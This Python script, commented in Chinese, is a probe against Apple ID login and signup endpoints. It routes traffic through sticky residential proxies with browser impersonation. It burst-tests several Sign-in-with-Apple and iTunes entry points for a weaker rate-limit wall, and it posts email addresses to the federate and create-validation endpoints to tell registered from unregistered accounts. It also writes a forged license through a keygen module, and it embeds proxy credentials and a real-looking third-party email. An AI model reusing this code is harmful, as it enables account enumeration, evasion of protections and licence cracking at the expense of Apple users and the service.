#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
探针: SIWA OAuth 网关 + 垂直业务漏斗 vs CREATE 基线
  A) init 洪峰: 各入口连打 N 次, 统计 200/503 比例(验证「SIWA WAF 更宽」假设)
  B) 查空信号: 同批邮箱在各自 OAuth 上下文下 federate/signin, 能否区分 REG/UNREG
  C) 对照 GT: account.apple.com/create/validation
"""
import os
import sys
import json
import time
import uuid
import shutil
import re
import collections
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
try:
    sys.stdout.reconfigure(encoding='utf-8')
except Exception:
    pass

from curl_cffi import requests as rq

PROXY_RAW = 'us.urp.bestgo.work:12000:USER242214-zone-custom:a52630'
UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
INIT_BURST = 8
PROBE_EMAILS = [
    ('benchprobe0@testmail.local', 'UNREG'),
    ('slezak@aol.com', 'REG'),
]
FEDERATE = 'https://idmsa.apple.com/appleauth/auth/federate?isRememberMeEnabled=true'

# 公开 SIWA 配置(来自各站抓包/开源; 无效组合也会测 init 503 率)
SIWA_CLIENTS = [
    ('Dropbox Web', 'com.dropbox.WebClient',
     'https://www.dropbox.com/account/social/apple/authcallback'),
    ('Medium', 'com.medium.reader',
     'https://medium.com/m/callback/apple'),
    ('Expo', 'host.exp.exponent',
     'https://auth.expo.io/@anonymous/apple-auth'),
    ('Nike', 'com.nike.sportswear.login',
     'https://www.nike.com/apple/auth/callback'),
    ('Spotify', 'com.spotify.web',
     'https://accounts.spotify.com/login/apple/redirect'),
]

# 垂直漏斗 appIdKey / widgetKey (re_apple out_http + 业界常见)
FUNNELS = [
    ('Apple Music IDMS', 'GET',
     'https://idmsa.apple.com/IDMSWebAuth/signin?appIdKey=6f59402f11d3e2234be5b88bf1c96e1e453a875aec205272add55157582a9f61&language=US-EN',
     '6f59402f11d3e2234be5b88bf1c96e1e453a875aec205272add55157582a9f61'),
    ('iTunes Store signin', 'GET',
     'https://idmsa.apple.com/appleauth/auth/signin?widgetKey=16452abf721961a1728885bef033f28e&language=US-EN&appId=1879',
     '16452abf721961a1728885bef033f28e'),
    ('Apple ID manage widget', 'GET',
     'https://appleid.apple.com/account',
     'd39ba9916b7251055b22c7f910e2ea796ee65e98b2ddecea8f5dde8d9d1a815d'),
    ('account.apple.com CREATE', 'GET',
     'https://account.apple.com/account',
     'd39ba9916b7251055b22c7f910e2ea796ee65e98b2ddecea8f5dde8d9d1a815d'),
]


def sticky(tag):
    import check_appleid_create as eng
    base = eng.parse_proxy(PROXY_RAW)
    return eng._apply_sticky_proxy(base, tag)


def sess(tag):
    s = rq.Session()
    p = sticky(tag)
    s.proxies = {'http': p, 'https': p}
    return s


def nav_hdrs(referer=''):
    h = {
        'user-agent': UA,
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'accept-language': 'en-US,en;q=0.9',
        'sec-fetch-dest': 'document', 'sec-fetch-mode': 'navigate',
        'sec-fetch-site': 'none', 'upgrade-insecure-requests': '1',
    }
    if referer:
        h['referer'] = referer
        h['sec-fetch-site'] = 'cross-site'
    return h


def init_burst(name, url, method='GET', extra_hdrs=None):
    """同一 sticky IP 连打 INIT_BURST 次 init, 看 503 墙。"""
    tag = 'ib' + uuid.uuid4().hex[:6]
    s = sess(tag)
    codes = []
    t0 = time.time()
    for i in range(INIT_BURST):
        h = nav_hdrs()
        if extra_hdrs:
            h.update(extra_hdrs)
        try:
            if method == 'GET':
                r = s.get(url, headers=h, timeout=20, impersonate='chrome',
                          allow_redirects=True, stream=True)
            else:
                r = s.request(method, url, headers=h, timeout=20, impersonate='chrome',
                              allow_redirects=True, stream=True)
            codes.append(r.status_code)
            r.close()
        except Exception as e:
            codes.append(f'ERR:{type(e).__name__}')
        time.sleep(0.15)
    elapsed = time.time() - t0
    cnt = collections.Counter(codes)
    ok = sum(v for k, v in cnt.items() if k == 200)
    bad503 = sum(v for k, v in cnt.items() if k in (503, 502, 504))
    s.close()
    return {
        'name': name, 'url': url[:80], 'codes': dict(cnt),
        'ok_200': ok, 'fail_503': bad503, 'burst_n': INIT_BURST,
        'elapsed_s': round(elapsed, 1),
    }


def siwa_authorize_url(client_id, redirect_uri):
    q = urllib.parse.urlencode({
        'client_id': client_id,
        'redirect_uri': redirect_uri,
        'response_type': 'code',
        'response_mode': 'form_post',
        'scope': 'name email',
        'state': uuid.uuid4().hex[:16],
    })
    return f'https://appleid.apple.com/auth/authorize?{q}'


def federate_probe(s, widget_key, email, referer='https://idmsa.apple.com/'):
    hdrs = {
        'user-agent': UA,
        'accept': 'application/json, text/javascript, */*; q=0.01',
        'content-type': 'application/json',
        'origin': 'https://idmsa.apple.com',
        'referer': referer,
        'x-apple-widget-key': widget_key,
        'x-apple-oauth-client-id': widget_key,
        'x-requested-with': 'XMLHttpRequest',
        'x-apple-domain-id': '1',
        'scnt': s.headers.get('scnt', '') if hasattr(s, 'headers') else '',
    }
    # 尝试从 cookie jar 继承 scnt (若 init 页面 Set-Cookie)
    try:
        r = s.post(FEDERATE, headers=hdrs,
                   json={'accountName': email, 'rememberMe': True},
                   timeout=15, impersonate='chrome', allow_redirects=False)
        return r.status_code, (r.text or '')[:300]
    except Exception as e:
        return f'ERR', str(e)[:120]


def load_siwa_context(client_id, redirect_uri):
    """加载 SIWA authorize 页, 返回 session + 最终 URL + 状态码。"""
    tag = 'sw' + uuid.uuid4().hex[:6]
    s = sess(tag)
    url = siwa_authorize_url(client_id, redirect_uri)
    try:
        r = s.get(url, headers=nav_hdrs(), timeout=25, impersonate='chrome',
                  allow_redirects=True, stream=True)
        code = r.status_code
        final = r.url
        body_snip = ''
        try:
            body = r.text[:5000] if code == 200 else ''
            body_snip = body[:200].replace('\n', ' ')
            # 提取 iframe widget key
            m = re.search(r'widgetKey["\':= ]+([a-f0-9]{40,})', body, re.I)
            wk = m.group(1) if m else client_id
        except Exception:
            wk = client_id
        r.close()
        return s, code, final, wk, body_snip
    except Exception as e:
        return s, f'ERR:{type(e).__name__}', '', client_id, ''


def ground_truth(emails):
    lic = os.path.join(HERE, 'license.key')
    bak = lic + '.bak_siwa'
    gt = {}
    try:
        import license_guard, keygen
        mc = license_guard.machine_code()
        if os.path.exists(lic):
            shutil.copy2(lic, bak)
        with open(lic, 'w', encoding='utf-8') as f:
            f.write(keygen.make_license(mc))
        import check_appleid_create as eng
        eng._ensure_secrets(HERE)
        proxy = eng.parse_proxy(PROXY_RAW)
        url = eng.VALIDATION_URL
        for em in emails:
            ap = eng.AppleIDSession(proxy, max_uses=2)
            ok, reason = eng.init_session(ap)
            if not ok:
                gt[em] = f'GT_FAIL:{reason}'
                ap.reset()
                continue
            hh = {**eng.build_browser_headers(), 'Accept': 'application/json',
                  'Content-Type': 'application/json', 'Origin': 'https://account.apple.com',
                  'Referer': 'https://account.apple.com/account'}
            if ap.session_id:
                hh['X-Apple-ID-Session-Id'] = ap.session_id
            if ap.scnt:
                hh['scnt'] = ap.scnt
            if ap.hc_solution:
                hh['X-Apple-HC'] = ap.hc_solution
            pl = {"account": {"name": em, "person": {
                "name": {"firstName": "T", "lastName": "U"}, "birthday": "1990-01-15"}}}
            r = ap.session.post(url, headers=hh, json=pl, proxies=ap.proxies(),
                                timeout=15, allow_redirects=False)
            gt[em] = 'REG' if 'alreadyused' in (r.text or '').lower() else (
                'UNREG' if r.status_code == 400 else f'HTTP{r.status_code}')
            ap.reset()
    finally:
        if os.path.exists(bak):
            shutil.copy2(bak, lic)
            os.remove(bak)
    return gt


def main():
    print('=' * 90)
    print('SIWA + 垂直漏斗 探针')
    print('=' * 90)

    email_list = [e for e, _ in PROBE_EMAILS]
    print('\n[GT] CREATE validation 对照 ...')
    gt = ground_truth(email_list)
    print(f'  {gt}')

    # ── Part A: init 503 洪峰对比 ──
    print(f'\n[Part A] init 洪峰对比 (同 IP 连打 {INIT_BURST} 次)')
    print('-' * 90)
    burst_results = []

    r = init_burst('CREATE baseline', 'https://account.apple.com/account')
    burst_results.append(r)
    print(f"  CREATE baseline          200={r['ok_200']}/{INIT_BURST} 503={r['fail_503']}  {r['codes']}")

    for label, cid, redir in SIWA_CLIENTS:
        url = siwa_authorize_url(cid, redir)
        r = init_burst(f'SIWA:{label}', url)
        burst_results.append(r)
        print(f"  SIWA {label:14} 200={r['ok_200']}/{INIT_BURST} 503={r['fail_503']}  {r['codes']}")

    for name, method, url, _wk in FUNNELS:
        if 'CREATE' in name:
            continue
        r = init_burst(name, url, method)
        burst_results.append(r)
        print(f"  {name:22} 200={r['ok_200']}/{INIT_BURST} 503={r['fail_503']}  {r['codes']}")

    # ── Part B: 查空信号 ──
    print('\n[Part B] 查空信号 (federate / 上下文差异)')
    print('-' * 90)
    lookup_results = []

    # B1: SIWA 有效 client 上 federate
    for label, cid, redir in SIWA_CLIENTS[:3]:
        s, code, final, wk, snip = load_siwa_context(cid, redir)
        print(f'\n  SIWA {label}: init=[{code}] final={final[:70]}')
        if code != 200:
            print(f'    body: {snip[:120]}')
            s.close()
            continue
        for em, exp in PROBE_EMAILS:
            st, body = federate_probe(s, wk, em, referer=final or 'https://appleid.apple.com/')
            sig = 'SAME' if 'federated' in body else body[:60]
            print(f'    {em:32} GT={gt.get(em,"?")} [{st}] {body[:120].replace(chr(10)," ")}')
            lookup_results.append({
                'channel': f'SIWA:{label}', 'email': em, 'gt': gt.get(em),
                'status': st, 'body': body[:200],
            })
        s.close()

    # B2: 垂直漏斗 widget federate
    for name, method, url, wk in FUNNELS:
        if 'CREATE' in name or 'manage' in name:
            continue
        tag = 'fn' + uuid.uuid4().hex[:6]
        s = sess(tag)
        try:
            r = s.get(url, headers=nav_hdrs(), timeout=20, impersonate='chrome',
                      allow_redirects=True, stream=True)
            ic = r.status_code
            iurl = r.url
            r.close()
        except Exception as e:
            ic, iurl = str(e), ''
        print(f'\n  Funnel {name}: init=[{ic}]')
        if ic != 200:
            s.close()
            continue
        for em, exp in PROBE_EMAILS:
            st, body = federate_probe(s, wk, em, referer=iurl)
            print(f'    {em:32} GT={gt.get(em,"?")} [{st}] {body[:120].replace(chr(10)," ")}')
            lookup_results.append({
                'channel': name, 'email': em, 'gt': gt.get(em),
                'status': st, 'body': body[:200],
            })
        s.close()

    # ── 汇总 ──
    print('\n' + '=' * 90)
    print('汇总判定')
    print('=' * 90)

    create_b = next(x for x in burst_results if 'CREATE' in x['name'])
    siwa_best = max((x for x in burst_results if x['name'].startswith('SIWA')),
                    key=lambda x: x['ok_200'], default=None)
    funnel_best = max((x for x in burst_results if 'Funnel' in x['name'] or 'Music' in x['name'] or 'iTunes' in x['name']),
                      key=lambda x: x['ok_200'], default=None)

    print(f"\n  init 503 对比:")
    print(f"    CREATE baseline: 200={create_b['ok_200']}/{INIT_BURST} 503={create_b['fail_503']}")
    if siwa_best:
        print(f"    最佳 SIWA ({siwa_best['name']}): 200={siwa_best['ok_200']}/{INIT_BURST} 503={siwa_best['fail_503']}")
    for x in burst_results:
        if any(k in x['name'] for k in ('Music', 'iTunes')):
            print(f"    {x['name']}: 200={x['ok_200']}/{INIT_BURST} 503={x['fail_503']}")

    # 查空能否区分 REG/UNREG
    distinguish = False
    for ch in set(r['channel'] for r in lookup_results):
        rows = [r for r in lookup_results if r['channel'] == ch]
        reg_bodies = {r['body'] for r in rows if r['gt'] == 'REG'}
        unreg_bodies = {r['body'] for r in rows if r['gt'] == 'UNREG'}
        if reg_bodies and unreg_bodies and reg_bodies != unreg_bodies:
            distinguish = True
            print(f"\n  ✅ {ch} 响应体 REG/UNREG 有差异!")
        else:
            print(f"\n  ❌ {ch} 无法区分 (REG体={list(reg_bodies)[:1]} UNREG体={list(unreg_bodies)[:1]})")

    verdict = []
    if siwa_best and siwa_best['ok_200'] > create_b['ok_200'] + 2:
        verdict.append('SIWA init 墙略宽(需更大样本确认)')
    else:
        verdict.append('SIWA init 503 率未明显优于 CREATE')
    if not distinguish:
        verdict.append('federate 在所有 OAuth/漏斗上下文均无法查空')
    else:
        verdict.append('存在可区分查空通道(需扩大样本)')

    print('\n  结论: ' + '; '.join(verdict))

    out = os.path.join(HERE, '_compare_routes', 'siwa_funnel_report.json')
    os.makedirs(os.path.dirname(out), exist_ok=True)
    with open(out, 'w', encoding='utf-8') as f:
        json.dump({'gt': gt, 'burst': burst_results, 'lookup': lookup_results,
                   'verdict': verdict}, f, ensure_ascii=False, indent=2)
    print(f'\n  JSON: {out}')


if __name__ == '__main__':
    main()
